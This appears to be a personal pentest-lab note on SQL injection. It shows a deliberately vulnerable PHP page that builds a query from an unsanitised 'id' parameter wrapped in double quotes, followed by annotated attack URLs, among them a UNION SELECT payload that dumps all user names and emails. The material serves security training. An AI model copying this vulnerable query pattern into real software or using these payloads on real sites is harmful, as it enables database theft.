# error-based-string6.php

```bash
vim error-based-string6.php
```

```php
<?php

// Include the database connection configuration and open a connection to the database
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Error Based String - Without quote</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">

  <?php
  // Check if the 'id' parameter is present in the GET request (URL)
  if (isset($_GET['id'])) {
    // Retrieve the 'id' parameter's value directly from user input (unsafe)
    $id = $_GET['id'];

    // Wrap the retrieved id in double quotes,
    // which is NOT standard SQL string quoting (standard is single quotes).
    // This still leaves the application vulnerable to SQL Injection!
    $id2 = '"' . $id . '"';

    // Construct the SQL query using double quotes around the id value.
    // Example resulting SQL: SELECT * FROM users WHERE id="2" LIMIT 0,1
    $query = "SELECT * FROM users WHERE id=$id2 LIMIT 0,1";

    // Uncomment the line below for debugging purpose, to see the generated SQL query on the page
    // echo $query . "<br>";

    // Execute the constructed query using the MySQLi connection
    $result = mysqli_query($connection, $query);

    // If the query fails, output the database error and stop the script
    if (!$result) {
      die("Database Query Failed: " . print_r(mysqli_error($connection), true));
    }

    // For every resulting user found by the query, display their id and username in blue text
    while ($row = mysqli_fetch_assoc($result)) {
      echo '<font color="#0000ff">';
      echo 'Your ID: - ' . $row['id'] . "<br>";
      echo 'Your User Name: - ' . $row['name'];
      echo '</font>';
    }
  }
  ?>

  </font>
</div>

</body>
</html>
```

> The URLs you shared target the `error-based-string6.php` script with typical error-based SQL injection payloads exploiting the `id` parameter enclosed in double quotes.

## Explanation:

1. **Normal request:**

```bash
http://192.0.2.31/web-pentest/error-based-string6.php?id=2
```

- Request with `id=2`

- SQL query likely:

```sql
SELECT * FROM users WHERE id="2" LIMIT 0,1
```

2. **Terminate original query with comment:**

```bash
http://192.0.2.31/web-pentest/error-based-string6.php?id=2" --+
```

- `2"` closes the quoted string.

- `--+` comments out the rest of the query (with `+` URL-encoded space).

- Prevents syntax errors from trailing characters.

> Resulting SQL:

```sql
SELECT * FROM users WHERE id="2" -- <rest commented out>
```

3. **Union-based data extraction:**
```text
http://192.0.2.31/web-pentest/error-based-string6.php?id=2" union all select group_concat(name),group_concat(email),3,4,5 from users --+
```

- Closes the double quotes with `"`.

- Injects `union all select` to extract data.

- `group_concat(name)` and `group_concat(email)` concatenate all usernames and emails.

- `3,4,5` are filler values matching the number of columns expected.

- `--+` comments the rest.

> Resulting SQL:

```sql
SELECT * FROM users WHERE id="2"
UNION ALL SELECT group_concat(name), group_concat(email), 3, 4, 5 FROM users -- <rest ignored>
```


## Summary

- Payloads close the quoted string in the query.

- Comment symbol (`--+`) stops query parsing after injection.

- `UNION ALL SELECT` extracts data columns matching original query column count.

- `group_concat()` aggregates multiple rows into single output fields.

> These demonstrate error-based SQL injection targeting string-quoted input parameters.

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — payloads for this PoC
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Database-Enumeration]] — enumerate extracted data
- [[Sqlmap]] — automate exploitation
